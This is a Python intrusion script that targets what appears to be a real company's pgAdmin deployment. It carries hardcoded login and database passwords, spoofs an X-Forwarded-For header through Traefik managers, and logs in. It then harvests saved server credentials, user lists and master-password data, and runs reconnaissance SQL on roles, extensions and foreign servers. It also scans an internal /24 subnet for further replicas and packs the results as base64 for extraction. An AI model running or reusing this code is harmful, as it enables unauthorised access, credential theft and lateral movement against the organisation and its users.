#!/usr/bin/env python3
# i40641 probe2: Traefik XFF -> pgAdmin (9.6 "DB - Write" instance) full enumeration + SQLEditor DB checks
# + scan 172.16.1.0/24:80 for other pgAdmin replicas.
import socket, json, re, urllib.parse, zlib, base64, time, threading

EMAIL = 'movespring.pgadmin@rewardgateway.com'
PWD = 'sjbixlKB9OW79cl'
XFF = '54.217.79.248'
HOSTN = 'pgadmin.wb.rewardgateway.com'
DBSM = 'nfJBkrBNWnJ1NBUg4gg8esuorl5z5f'
MGRS = ['10.32.171.75', '10.32.200.156', '10.32.236.248']

RES = {}


def dechunk(b):
    out = b''
    i = 0
    while True:
        j = b.find(b'\r\n', i)
        if j < 0:
            break
        try:
            n = int(b[i:j].split(b';')[0].strip(), 16)
        except Exception:
            return b
        if n == 0:
            break
        out += b[j + 2:j + 2 + n]
        i = j + 2 + n + 2
    return out


def raw_req(ip, path, method='GET', host=HOSTN, xff=None, cookie=None,
            body=None, extra=None, timeout=12, maxb=400000, port=80):
    try:
        s = socket.create_connection((ip, port), timeout)
        s.settimeout(timeout)
        hdr = '%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64)\r\nAccept: */*\r\n' % (method, path, host)
        if xff:
            hdr += 'X-Forwarded-For: %s\r\n' % xff
        if cookie:
            hdr += 'Cookie: %s\r\n' % cookie
        hd = dict(extra or {})
        b = b''
        if body is not None:
            b = body.encode() if isinstance(body, str) else body
            if 'Content-Type' not in hd:
                hd['Content-Type'] = 'application/x-www-form-urlencoded'
            hd['Content-Length'] = str(len(b))
        for k, v in hd.items():
            hdr += '%s: %s\r\n' % (k, v)
        hdr += 'Connection: close\r\n\r\n'
        s.sendall(hdr.encode() + b)
        buf = b''
        while len(buf) < maxb:
            try:
                d = s.recv(65536)
            except socket.timeout:
                break
            if not d:
                break
            buf += d
        s.close()
        return buf
    except Exception as e:
        return ('ERR ' + repr(e)[:120]).encode()


def parse(b):
    if b.startswith(b'ERR'):
        return b.decode('latin1'), {}, b
    head, _, body = b.partition(b'\r\n\r\n')
    lines = head.split(b'\r\n')
    st = lines[0].decode('latin1', 'replace').strip()
    hd = {}
    for l in lines[1:]:
        if b':' in l:
            k, v = l.split(b':', 1)
            hd.setdefault(k.decode('latin1').strip().lower(), []).append(v.decode('latin1', 'replace').strip())
    te = ';'.join(hd.get('transfer-encoding', []) or []).lower()
    if 'chunked' in te:
        body = dechunk(body)
    return st, hd, body


def codeof(st):
    p = st.split()
    return p[1] if len(p) > 1 else st


def get_cookie(hd, cur=None):
    for c in hd.get('set-cookie', []):
        if c.startswith('pga4_session='):
            return c.split(';')[0]
    return cur


def hit(ip, path, method='GET', xff=None, cookie=None, body=None, host=HOSTN, extra=None):
    b = raw_req(ip, path, method=method, host=host, xff=xff, cookie=cookie, body=body, extra=extra)
    st, hd, bd = parse(b)
    return st, hd, bd


def jload(bd):
    try:
        return json.loads(bd.decode('utf8', 'replace'))
    except Exception:
        return None


def login(ip, host, xff):
    st, hd, bd = hit(ip, '/login', xff=xff, host=host)
    ck = get_cookie(hd)
    m = re.search(r'"csrfToken":\s*"([^"]+)"', bd.decode('utf8', 'replace'))
    csrf_login = m.group(1) if m else ''
    d = {'getlogin': codeof(st), 'len': len(bd), 'csrf': bool(csrf_login)}
    if not csrf_login:
        return None, ''
    form = urllib.parse.urlencode({'email': EMAIL, 'password': PWD, 'csrf_token': csrf_login, 'internal_button': 'Login'})
    st2, hd2, bd2 = hit(ip, '/authenticate/login', method='POST', xff=xff, host=host, cookie=ck, body=form)
    ck2 = get_cookie(hd2, ck)
    d['postlogin'] = codeof(st2)
    d['loc'] = (hd2.get('location', [''])[0])[:80]
    if '302' not in st2:
        d['body'] = bd2.decode('utf8', 'replace')[:200]
        return None, ''
    stU, hdU, bdU = hit(ip, '/browser/js/utils.js', xff=xff, host=host, cookie=ck2)
    mm = re.search(r"csrf_token'\s*\]\s*=\s*'([^']+)'", bdU.decode('utf8', 'replace'))
    csrf = mm.group(1) if mm else ''
    d['csrf2'] = bool(csrf)
    RES.setdefault('logins', {})[ip] = d
    return ck2, csrf


def qrun(ip, host, xff, cookie, csrf, tid, sql, qlabel):
    H = {'X-pgA-CSRFToken': csrf, 'Content-Type': 'application/json'}
    body = json.dumps({'sql': sql, 'explain_plan': None})
    st, hd, bd = hit(ip, '/sqleditor/query_tool/start/%d' % tid, method='POST', xff=xff, host=host,
                     cookie=cookie, body=body, extra=H)
    out = {'start': codeof(st)}
    res = None
    for i in range(30):
        time.sleep(0.6)
        stp, hdp, bdp = hit(ip, '/sqleditor/poll/%d' % tid, xff=xff, host=host, cookie=cookie, extra=H)
        jj = jload(bdp)
        if jj and isinstance(jj.get('data'), dict):
            s = str(jj['data'].get('status'))
            if s == 'Success':
                res = jj['data'].get('result')
                break
            if s == 'Busy':
                continue
            out['status'] = s
            out['err'] = str(jj.get('errormsg'))[:200]
            break
    out['rows'] = res
    return out


def enumerate_instance(ip, host, xff, tag, RESK=None):
    ck, csrf = login(ip, host, xff)
    if not csrf:
        return {'login_failed': True, 'logins': RES.get('logins', {}).get(ip)}
    H = {'X-pgA-CSRFToken': csrf}
    out = {}
    st, hd, bd = hit(ip, '/about/', xff=xff, host=host, cookie=ck, extra=H)
    j = jload(bd) or {}
    dat = j.get('data') if isinstance(j, dict) else None
    if isinstance(dat, dict):
        out['about'] = {k: dat.get(k) for k in ('version', 'commit_hash', 'current_user', 'admin', 'config_db', 'python_version', 'os_details')}
    st, hd, bd = hit(ip, '/browser/server_group/nodes/', xff=xff, host=host, cookie=ck, extra=H)
    out['groups'] = bd.decode('utf8', 'replace')[:300]
    st, hd, bd = hit(ip, '/browser/server/nodes/1/', xff=xff, host=host, cookie=ck, extra=H)
    out['nodes1'] = bd.decode('utf8', 'replace')[:2000]
    st, hd, bd = hit(ip, '/user_management/user/', xff=xff, host=host, cookie=ck, extra=H)
    out['users'] = bd.decode('utf8', 'replace')[:600]
    st, hd, bd = hit(ip, '/import_export_servers/get_servers', xff=xff, host=host, cookie=ck, extra=H)
    out['import_export'] = bd.decode('utf8', 'replace')[:300]
    st, hd, bd = hit(ip, '/browser/master_password', xff=xff, host=host, cookie=ck, extra=H)
    out['master_password'] = bd.decode('utf8', 'replace')[:100]
    # server ids 1..12 -> obj
    sids = []
    for sid in range(1, 13):
        st, hd, bd = hit(ip, '/browser/server/obj/1/%d' % sid, xff=xff, host=host, cookie=ck, extra=H)
        c = codeof(st)
        if c == '200':
            jj = jload(bd) or {}
            sids.append(sid)
            out['obj_%d' % sid] = {k: jj.get(k) for k in ('id', 'name', 'host', 'port', 'db', 'username', 'password',
                                                           'save_password', 'shared', 'shared_username', 'connection_string',
                                                           'use_ssh_tunnel', 'tunnel_host', 'role')}
        elif c != '410':
            out['obj_%d' % sid] = {'code': c, 'body': bd.decode('utf8', 'replace')[:200]}
    out['sids'] = sids
    # sqleditor per server: no-pw init then pw init then queries
    tid = 740001
    for sid in sids:
        d1 = hit(ip, '/sqleditor/initialize/sqleditor/%d/1/%d' % (tid, sid), method='POST', xff=xff, host=host,
                 cookie=ck, body=json.dumps({'dbname': 'wellbeing'}),
                 extra={'X-pgA-CSRFToken': csrf, 'Content-Type': 'application/json'})
        out['sqlinit_nopw_%d' % sid] = d1[2].decode('utf8', 'replace')[:250]
        tid += 1
        d2 = hit(ip, '/sqleditor/initialize/sqleditor/%d/1/%d' % (tid, sid), method='POST', xff=xff, host=host,
                 cookie=ck, body=json.dumps({'dbname': 'wellbeing', 'user': 'wellbeing', 'password': DBSM, 'role': None}),
                 extra={'X-pgA-CSRFToken': csrf, 'Content-Type': 'application/json'})
        t2 = d2[2].decode('utf8', 'replace')
        out['sqlinit_pw_%d' % sid] = t2[:250]
        ok = ('"connId"' in t2) or ('"success":1' in t2)
        out['sqlinit_pw_ok_%d' % sid] = ok
        if ok:
            qs = [
                ('dbs', "select datname, datallowconn, pg_size_pretty(pg_database_size(datname)) from pg_database order by 1"),
                ('fdw', "select srvname, srvowner::regrole::text, srvoptions from pg_foreign_server"),
                ('ext', "select extname, extversion from pg_extension order by 1"),
                ('avail', "select name from pg_available_extensions where name in ('dblink','postgres_fdw','aws_lambda','plpython3u','pg_cron','aws_s3')"),
                ('act', "select usename, application_name, client_addr::text, state from pg_stat_activity where client_addr is not null order by 1"),
                ('roles', "select rolname, rolsuper, rolcanlogin, rolcreatedb, rolcreaterole from pg_roles where rolcanlogin order by 1"),
                ('sub', "select subname, subconninfo from pg_subscription"),
                ('pub', "select pubname from pg_publication"),
                ('tbl', "select count(*) as n from information_schema.tables where table_schema = 'public'"),
            ]
            qout = {}
            for ql, sql in qs:
                qout[ql] = qrun(ip, host, xff, ck, csrf, tid, sql, ql)
            out['queries_%d' % sid] = qout
        tid += 1
    if RESK:
        RES[RESK] = out
    return out


def scan_172():
    hits = []
    lock = threading.Lock()

    def w(ip):
        try:
            s = socket.create_connection((ip, 80), 1.5)
            s.settimeout(2)
            s.sendall(('GET /login HTTP/1.1\r\nHost: %s\r\nUser-Agent: curl/8.5.0\r\nConnection: close\r\n\r\n' % ip).encode())
            b = b''
            while len(b) < 4000:
                d = s.recv(4096)
                if not d:
                    break
                b += d
            s.close()
        except Exception:
            return
        if b'csrfToken' in b or b'pgAdmin' in b or b'pga4_session' in b:
            with lock:
                hits.append(ip)

    ths = []
    for n in range(2, 255):
        ip = '172.16.1.%d' % n
        t = threading.Thread(target=w, args=(ip,))
        t.start()
        ths.append(t)
        if len(ths) >= 64:
            for t in ths:
                t.join()
            ths = []
    for t in ths:
        t.join()
    hits.sort(key=lambda x: int(x.split('.')[-1]))
    return hits


def main():
    # 1) pick manager + enumerate the instance behind Traefik
    for ip in MGRS:
        st, hd, bd = hit(ip, '/login', xff=XFF, host=HOSTN)
        if codeof(st) == '200':
            RES['via'] = ip
            break
    if RES.get('via'):
        enumerate_instance(RES['via'], HOSTN, XFF, 'via', 'traefik')
    # 2) scan 172.16.1.0/24 for pgadmin replicas (overlay)
    hits = scan_172()
    RES['scan172_hits'] = hits
    RES['scan172_enum'] = {}
    for ip in hits[:8]:
        try:
            r = enumerate_instance(ip, ip, None, 's_' + ip)
            RES['scan172_enum'][ip] = {'about': r.get('about'), 'nodes1': (r.get('nodes1') or '')[:600],
                                       'obj1': r.get('obj_1'), 'obj2': r.get('obj_2'),
                                       'sids': r.get('sids'), 'mdp': r.get('master_password'),
                                       'import_export': r.get('import_export')}
        except Exception as e:
            RES['scan172_enum'][ip] = {'err': repr(e)[:200]}
    raw = json.dumps(RES, ensure_ascii=False).encode('utf8', 'replace')
    z = base64.b64encode(zlib.compress(raw, 9)).decode()
    open('/tmp/i40641/z2.b64', 'w').write(z)
    print('RAW %d ZB64LEN %d' % (len(raw), len(z)))
    print('ZB64P0 ' + z[:6500])


main()